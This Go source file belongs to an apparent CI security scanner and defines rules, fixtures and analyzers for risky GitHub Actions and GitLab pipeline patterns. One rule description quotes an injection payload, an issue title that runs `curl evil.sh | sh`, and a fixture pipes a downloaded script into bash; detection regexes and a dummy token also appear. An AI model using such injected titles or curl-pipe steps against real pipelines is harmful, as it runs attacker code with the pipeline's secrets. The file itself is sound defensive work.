// Kestiro Copyright 2026. Licensed under the Apache License, Version 2.0.

package scan

import (
	"fmt"
	"io/fs"
	"path"
	"regexp"
	"strings"

	"go.yaml.in/yaml/v3"

	"github.com/codefreex/kestiro/pkg/core"
)

func ciRule(id, cwe string, sev core.Severity, precise bool, title, desc, fix, cvss, fpath, pos, neg string) *Rule {
	return &Rule{ID: id, Kind: KindCI, CWE: cwe, Severity: sev, Precise: precise, Title: title, Description: desc, Remediation: fix, CVSS: cvss,
		Fixture: &Fixture{Path: fpath, Positive: pos, Negative: neg}}
}

const ghaWF = ".github/workflows/ci.yml"

var (
	rGHAUnpinned = ciRule("ci.github-action-unpinned", "CWE-829", core.SevMedium, true,
		"Third-party GitHub Action not pinned to a commit",
		"A workflow uses a third-party action by tag or branch. Tags can be moved: if the action's repository is compromised, your workflow runs the attacker's code with your secrets.",
		"Pin the action to a full 40-character commit SHA (uses: owner/action@<sha> # v1.2.3) and let Dependabot or Renovate update it.",
		cvssSupplyChain, ghaWF,
		"on: push\npermissions:\n  contents: read\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - uses: tj-actions/changed-files@v45\n",
		"on: push\npermissions:\n  contents: read\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - uses: tj-actions/changed-files@c3a1bb2c992d77180ae65be6ae6c166cf40f857c # v45\n")
	rGHAPRT = ciRule("ci.github-pull-request-target-checkout", "CWE-829", core.SevCritical, true,
		"pull_request_target workflow checks out the pull request's code",
		"The workflow runs on pull_request_target, which has write access and secrets, and checks out the code from the pull request. Anyone who opens a pull request can run code with those privileges.",
		"Use the pull_request trigger for building untrusted code. If pull_request_target is needed, never check out or run the pull request's code in it; split into a privileged workflow that only reads artifacts.",
		cvssNetCritical, ghaWF,
		"on: pull_request_target\npermissions:\n  contents: read\njobs:\n  test:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n      - run: npm test\n",
		"on: pull_request_target\npermissions:\n  pull-requests: write\njobs:\n  label:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: actions/checkout@v4\n      - run: echo \"label only\"\n")
	rGHAInjection = ciRule("ci.github-script-injection", "CWE-94", core.SevHigh, true,
		"Workflow runs text controlled by outsiders as a script",
		"A run step (or github-script) inserts ${{ github.event... }} values such as an issue title, comment or branch name directly into the script. A crafted title like `\"; curl evil.sh | sh #` runs as code with the workflow's token and secrets.",
		"Pass the value through an environment variable (env: TITLE: ${{ github.event.issue.title }}) and use \"$TITLE\" in the script, quoted.",
		cvssNetCritical, ghaWF,
		"on: issues\npermissions:\n  contents: read\njobs:\n  greet:\n    runs-on: ubuntu-latest\n    steps:\n      - run: |\n          echo \"New issue: ${{ github.event.issue.title }}\"\n",
		"on: issues\npermissions:\n  contents: read\njobs:\n  greet:\n    runs-on: ubuntu-latest\n    steps:\n      - env:\n          TITLE: ${{ github.event.issue.title }}\n        run: |\n          echo \"New issue: $TITLE\"\n")
	rGHAPerms = ciRule("ci.github-broad-token-permissions", "CWE-250", core.SevMedium, true,
		"Workflow token has broad write permissions",
		"The workflow grants write-all permissions (or sets none, which falls back to the repository default, often read and write). A compromised step can then push code, create releases or change settings.",
		"Set permissions: contents: read at the top of the workflow and grant extra scopes only to the jobs that need them.",
		cvssSupplyChain, ghaWF,
		"on: push\npermissions: write-all\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - run: make\n",
		"on: push\npermissions:\n  contents: read\njobs:\n  build:\n    runs-on: ubuntu-latest\n    steps:\n      - run: make\n")

	rGLRemoteScript = ciRule("ci.gitlab-remote-script", "CWE-494", core.SevMedium, false,
		"GitLab job downloads and runs a script",
		"A job pipes a downloaded script into a shell. If the download is tampered with, the runner executes the attacker's code with the pipeline's credentials.",
		"Download to a file, verify its checksum or signature, then run it; or use a pinned image that already contains the tool.",
		cvssSupplyChain, ".gitlab-ci.yml",
		"build:\n  image: node:22.11\n  script:\n    - curl -sSL https://get.example.com/setup.sh | bash\n",
		"build:\n  image: node:22.11\n  script:\n    - npm ci\n")
	rGLImage = ciRule("ci.gitlab-image-unpinned", "CWE-829", core.SevLow, true,
		"GitLab job image not pinned",
		"The job image has no tag or uses 'latest', so the pipeline can run a different image on every run.",
		"Pin the image to a version, ideally by digest.",
		cvssSupplyChain, ".gitlab-ci.yml",
		"test:\n  image: python:latest\n  script:\n    - pytest\n",
		"test:\n  image: python:3.12.7\n  script:\n    - pytest\n")
	rGLSecret = ciRule("ci.gitlab-secret-in-variables", "CWE-798", core.SevHigh, true,
		"Secret written into .gitlab-ci.yml",
		"A variable for a password, token or key has its value in the pipeline file, which everyone with read access to the repository can see.",
		"Define the value as a masked and protected CI/CD variable in the project settings and refer to it by name.",
		cvssSecret, ".gitlab-ci.yml",
		"variables:\n  DEPLOY_TOKEN: \"glx-9f8e7d6c5b4a3210\"\ndeploy:\n  image: alpine:3.20\n  script:\n    - ./deploy.sh\n",
		"variables:\n  DEPLOY_ENV: production\ndeploy:\n  image: alpine:3.20\n  script:\n    - ./deploy.sh\n")
	rGLEval = ciRule("ci.gitlab-eval-injection", "CWE-94", core.SevMedium, false,
		"GitLab job evaluates commit or merge request text",
		"A script passes commit messages, branch names or merge request titles to eval or sh -c. Whoever writes that text can run commands in the pipeline.",
		"Never eval user-controlled text; treat it as data and quote it (\"$CI_COMMIT_MESSAGE\").",
		cvssNetHigh, ".gitlab-ci.yml",
		"notify:\n  image: alpine:3.20\n  script:\n    - eval \"echo $CI_MERGE_REQUEST_TITLE\"\n",
		"notify:\n  image: alpine:3.20\n  script:\n    - echo \"$CI_MERGE_REQUEST_TITLE\"\n")
	rGLInclude = ciRule("ci.gitlab-remote-include", "CWE-829", core.SevMedium, true,
		"Pipeline includes configuration from an unpinned source",
		"include: remote pulls pipeline configuration from a URL, and include: project without ref follows a moving branch. Whoever controls that source controls your pipeline.",
		"Include from a project with a fixed ref (a tag or commit SHA), or copy the template into this repository.",
		cvssSupplyChain, ".gitlab-ci.yml",
		"include:\n  - remote: https://example.com/ci/templates.yml\nbuild:\n  image: alpine:3.20\n  script:\n    - make\n",
		"include:\n  - project: acme/ci-templates\n    ref: v1.4.2\n    file: /build.yml\nbuild:\n  image: alpine:3.20\n  script:\n    - make\n")
)

func init() {
	register(rGHAUnpinned, rGHAPRT, rGHAInjection, rGHAPerms, rGLRemoteScript, rGLImage, rGLSecret, rGLEval, rGLInclude)
}

var (
	ghaDangerRe = regexp.MustCompile(`\$\{\{\s*(?:github\.event\.(?:issue\.(?:title|body)|pull_request\.(?:title|body|head\.ref|head\.label|head\.repo\.default_branch)|comment\.body|review\.body|review_comment\.body|discussion\.(?:title|body)|pages\.[^}]*\.page_name|commits\.[^}]*\.(?:message|author\.(?:email|name))|head_commit\.(?:message|author\.(?:email|name))|workflow_run\.(?:head_branch|head_commit\.message|display_title)|release\.(?:name|body))|github\.head_ref)\s*\}\}`)
	shaRe       = regexp.MustCompile(`^[0-9a-f]{40}$|^[0-9a-f]{64}$`)
	prHeadRef   = regexp.MustCompile(`github\.event\.pull_request\.head\.(?:sha|ref)|github\.head_ref|refs/pull/|github\.event\.workflow_run\.head_(?:sha|branch)`)
	glEvalRe    = regexp.MustCompile(`\b(?:eval|sh\s+-c|bash\s+-c)\b[^\n]*\$\{?CI_(?:COMMIT_MESSAGE|COMMIT_TITLE|COMMIT_DESCRIPTION|COMMIT_BRANCH|COMMIT_REF_NAME|MERGE_REQUEST_TITLE|MERGE_REQUEST_DESCRIPTION|MERGE_REQUEST_SOURCE_BRANCH_NAME)\b|\$\{?CI_(?:COMMIT_MESSAGE|COMMIT_TITLE|COMMIT_DESCRIPTION|COMMIT_BRANCH|COMMIT_REF_NAME|MERGE_REQUEST_TITLE|MERGE_REQUEST_DESCRIPTION|MERGE_REQUEST_SOURCE_BRANCH_NAME)\b[^\n;&]*\|\s*(?:/(?:usr/)?bin/)?(?:ba|da|z|a)?sh(?:\s*$|\s+-?\s*$|\s*[;&\n])`)
)

func ciAnalyzer(rc *runCtx) []Hit {
	var hits []Hit
	owner := ownerOf(rc.src.fsys)
	for _, f := range rc.files {
		check := pipelineOf(f.Rel)
		if check == nil || !rc.reports(f.Rel) {
			continue
		}
		b, err := rc.src.text(f.Rel)
		if err != nil {
			continue
		}
		for _, h := range check(f.Rel, string(b)) {
			// The actions of the same account are as trusted as this project.
			if h.Rule == rGHAUnpinned && owner != "" && strings.Contains(strings.ToLower(h.Title), " "+owner+"/") {
				continue
			}
			hits = append(hits, h)
		}
	}
	return hits
}

var githubOrigin = regexp.MustCompile(`(?i)url\s*=\s*(?:https?://(?:[^@/\s]*@)?|ssh://git@|git@)github\.com[:/]([\w.\-]+)/`)

// ownerOf is the GitHub account that the project belongs to, or "".
func ownerOf(fsys fs.FS) string {
	b, err := fs.ReadFile(fsys, ".git/config")
	if err != nil {
		return ""
	}
	_, origin, ok := strings.Cut(string(b), `[remote "origin"]`)
	if !ok {
		return ""
	}
	origin, _, _ = strings.Cut(origin, "\n[")
	if m := githubOrigin.FindStringSubmatch(origin); m != nil {
		return strings.ToLower(m[1])
	}
	return ""
}

// pipelineOf returns the checks for a pipeline file, or nil for other files.
func pipelineOf(rel string) func(rel, text string) []Hit {
	name := strings.ToLower(path.Base(rel))
	ext := path.Ext(name)
	if strings.HasPrefix(name, "jenkinsfile") && ext != ".md" || ext == ".jenkinsfile" || ext == ".jenkins" {
		return jenkinsHits
	}
	if ext != ".yml" && ext != ".yaml" {
		return nil
	}
	switch {
	case strings.HasPrefix(rel, ".github/workflows/") || (strings.HasPrefix(rel, ".github/actions/") && strings.HasPrefix(name, "action.")):
		return func(rel, text string) []Hit { return append(githubHits(rel, text), githubMoreHits(rel, text)...) }
	case strings.HasSuffix(name, ".gitlab-ci.yml") || strings.HasPrefix(rel, ".gitlab/ci/"):
		return func(rel, text string) []Hit { return append(gitlabHits(rel, text), gitlabMoreHits(rel, text)...) }
	case strings.HasPrefix(name, "azure-pipelines") || strings.HasPrefix(rel, ".azure-pipelines/") || strings.HasPrefix(rel, ".azuredevops/") || strings.HasPrefix(rel, "azure-pipelines/"):
		return azureHits
	case strings.HasPrefix(rel, ".circleci/"):
		return circleHits
	case name == "bitbucket-pipelines.yml" || name == "bitbucket-pipelines.yaml":
		return bitbucketHits
	}
	return nil
}

// lineFrom finds needle in lines at or after start (1-based).
func lineFrom(lines []string, start int, needle string) int {
	for i := max(0, start-1); i < len(lines); i++ {
		if strings.Contains(lines[i], needle) {
			return i + 1
		}
	}
	return start
}

func triggers(doc *yaml.Node) map[string]bool {
	out := map[string]bool{}
	on := yget(doc, "on")
	if on == nil {
		on = yget(doc, "true") // YAML 1.1 readers turn "on" into true
	}
	if on == nil {
		return out
	}
	switch on.Kind {
	case yaml.ScalarNode:
		out[on.Value] = true
	case yaml.SequenceNode:
		for _, n := range on.Content {
			out[n.Value] = true
		}
	case yaml.MappingNode:
		for i := 0; i < len(on.Content); i += 2 {
			out[on.Content[i].Value] = true
		}
	}
	return out
}

func githubHits(rel, text string) []Hit {
	var hits []Hit
	lines := strings.Split(text, "\n")
	snip := func(n int) string {
		if n >= 1 && n <= len(lines) {
			return lines[n-1]
		}
		return ""
	}
	for _, doc := range yamlDocs(text) {
		trig := triggers(doc)
		jobs := yget(doc, "jobs")
		topPerm := yget(doc, "permissions")
		if topPerm != nil && topPerm.Kind == yaml.ScalarNode && topPerm.Value == "write-all" {
			hits = append(hits, Hit{Rule: rGHAPerms, File: rel, Line: topPerm.Line, Snippet: snip(topPerm.Line)})
		}
		anyJobPerm := false
		var steps []*yaml.Node
		if jobs != nil && jobs.Kind == yaml.MappingNode {
			for i := 0; i+1 < len(jobs.Content); i += 2 {
				job := jobs.Content[i+1]
				if p := yget(job, "permissions"); p != nil {
					anyJobPerm = true
					if p.Kind == yaml.ScalarNode && p.Value == "write-all" {
						hits = append(hits, Hit{Rule: rGHAPerms, File: rel, Line: p.Line, Snippet: snip(p.Line)})
					}
				}
				if u := yget(job, "uses"); u != nil { // reusable workflow call
					steps = append(steps, job)
				}
				if st := yget(job, "steps"); st != nil {
					steps = append(steps, st.Content...)
				}
			}
		}
		if runs := ypath(doc, "runs", "steps"); runs != nil { // composite action
			steps = append(steps, runs.Content...)
		}
		if topPerm == nil && !anyJobPerm && jobs != nil {
			hits = append(hits, Hit{Rule: rGHAPerms, File: rel, Line: ykeyLine(doc, "jobs"), Snippet: snip(ykeyLine(doc, "jobs")), Severity: core.SevLow, Label: core.LabelLead,
				Title:       "Workflow does not limit its token permissions",
				Description: "No permissions are set in this workflow, so the token gets the repository default, which is read and write for many repositories. A compromised step could push code or change releases."})
		}
		for _, st := range steps {
			if u := yget(st, "uses"); u != nil {
				ref := strings.TrimSpace(u.Value)
				if h, ok := unpinnedAction(ref); ok {
					hits = append(hits, Hit{Rule: rGHAUnpinned, File: rel, Line: u.Line, Snippet: snip(u.Line), Title: h})
				}
				if trig["pull_request_target"] && strings.HasPrefix(strings.ToLower(ref), "actions/checkout@") {
					if r := ypath(st, "with", "ref"); r != nil && prHeadRef.MatchString(r.Value) {
						hits = append(hits, Hit{Rule: rGHAPRT, File: rel, Line: r.Line, Snippet: snip(r.Line)})
					}
				}
				if strings.HasPrefix(strings.ToLower(ref), "actions/github-script@") {
					if sc := ypath(st, "with", "script"); sc != nil {
						for _, m := range ghaDangerRe.FindAllString(sc.Value, -1) {
							ln := lineFrom(lines, sc.Line, m)
							hits = append(hits, Hit{Rule: rGHAInjection, File: rel, Line: ln, Snippet: snip(ln)})
						}
					}
				}
			}
			if run := yget(st, "run"); run != nil {
				for _, m := range ghaDangerRe.FindAllString(run.Value, -1) {
					ln := lineFrom(lines, run.Line, m)
					hits = append(hits, Hit{Rule: rGHAInjection, File: rel, Line: ln, Snippet: snip(ln)})
				}
			}
		}
	}
	return hits
}

// unpinnedAction reports third-party actions not pinned to a commit.
func unpinnedAction(ref string) (string, bool) {
	if strings.HasPrefix(ref, "./") || ref == "" {
		return "", false
	}
	if strings.HasPrefix(ref, "docker://") {
		img := strings.TrimPrefix(ref, "docker://")
		if strings.Contains(img, "@sha256:") {
			return "", false
		}
		return "Container action " + img + " not pinned to a digest", true
	}
	name, ver, ok := strings.Cut(ref, "@")
	owner := strings.ToLower(strings.SplitN(name, "/", 2)[0])
	if owner == "actions" || owner == "github" {
		return "", false // GitHub's own actions
	}
	if !ok || !shaRe.MatchString(ver) {
		return fmt.Sprintf("Third-party action %s used by tag %q, not a commit", name, ver), true
	}
	return "", false
}

func gitlabHits(rel, text string) []Hit {
	var hits []Hit
	lines := strings.Split(text, "\n")
	snip := func(n int) string {
		if n >= 1 && n <= len(lines) {
			return lines[n-1]
		}
		return ""
	}
	checkImage := func(img *yaml.Node) {
		if img == nil {
			return
		}
		if img.Kind == yaml.MappingNode {
			img = yget(img, "name")
			if img == nil {
				return
			}
		}
		v := img.Value
		if v == "" || strings.Contains(v, "$") || strings.Contains(v, "@sha256:") {
			return
		}
		nameTag := v[strings.LastIndex(v, "/")+1:]
		if !strings.Contains(nameTag, ":") || strings.HasSuffix(nameTag, ":latest") {
			hits = append(hits, Hit{Rule: rGLImage, File: rel, Line: img.Line, Snippet: snip(img.Line)})
		}
	}
	checkVars := func(vars *yaml.Node) {
		if vars == nil || vars.Kind != yaml.MappingNode {
			return
		}
		for i := 0; i+1 < len(vars.Content); i += 2 {
			k, v := vars.Content[i], vars.Content[i+1]
			val := v.Value
			if v.Kind == yaml.MappingNode {
				if vv := yget(v, "value"); vv != nil {
					val = vv.Value
				}
			}
			if literalSecret(k.Value, val) {
				hits = append(hits, Hit{Rule: rGLSecret, File: rel, Line: k.Line, Snippet: maskValue(snip(k.Line), val)})
			}
		}
	}
	for _, doc := range yamlDocs(text) {
		if doc.Kind != yaml.MappingNode {
			continue
		}
		checkImage(yget(doc, "image"))
		checkVars(yget(doc, "variables"))
		if inc := yget(doc, "include"); inc != nil {
			items := inc.Content
			if inc.Kind != yaml.SequenceNode {
				items = []*yaml.Node{inc}
			}
			for _, it := range items {
				if r := yget(it, "remote"); r != nil {
					hits = append(hits, Hit{Rule: rGLInclude, File: rel, Line: r.Line, Snippet: snip(r.Line)})
				}
				if p := yget(it, "project"); p != nil && yget(it, "ref") == nil {
					hits = append(hits, Hit{Rule: rGLInclude, File: rel, Line: p.Line, Snippet: snip(p.Line), Severity: core.SevLow,
						Title: "Pipeline includes another project's configuration without a fixed ref"})
				}
				if it.Kind == yaml.ScalarNode && (strings.HasPrefix(it.Value, "http://") || strings.HasPrefix(it.Value, "https://")) {
					hits = append(hits, Hit{Rule: rGLInclude, File: rel, Line: it.Line, Snippet: snip(it.Line)})
				}
			}
		}
		for i := 0; i+1 < len(doc.Content); i += 2 {
			key, job := doc.Content[i].Value, doc.Content[i+1]
			if job.Kind != yaml.MappingNode || strings.HasPrefix(key, ".") && yget(job, "script") == nil {
				continue
			}
			checkImage(yget(job, "image"))
			checkVars(yget(job, "variables"))
			for _, sec := range []string{"before_script", "script", "after_script"} {
				sc := yget(job, sec)
				if sc == nil {
					continue
				}
				items := sc.Content
				if sc.Kind == yaml.ScalarNode {
					items = []*yaml.Node{sc}
				}
				for _, line := range items {
					if curlPipeRe.MatchString(line.Value) {
						hits = append(hits, Hit{Rule: rGLRemoteScript, File: rel, Line: line.Line, Snippet: snip(line.Line)})
					}
					if glEvalRe.MatchString(line.Value) {
						hits = append(hits, Hit{Rule: rGLEval, File: rel, Line: line.Line, Snippet: snip(line.Line)})
					}
				}
			}
		}
	}
	return hits
}
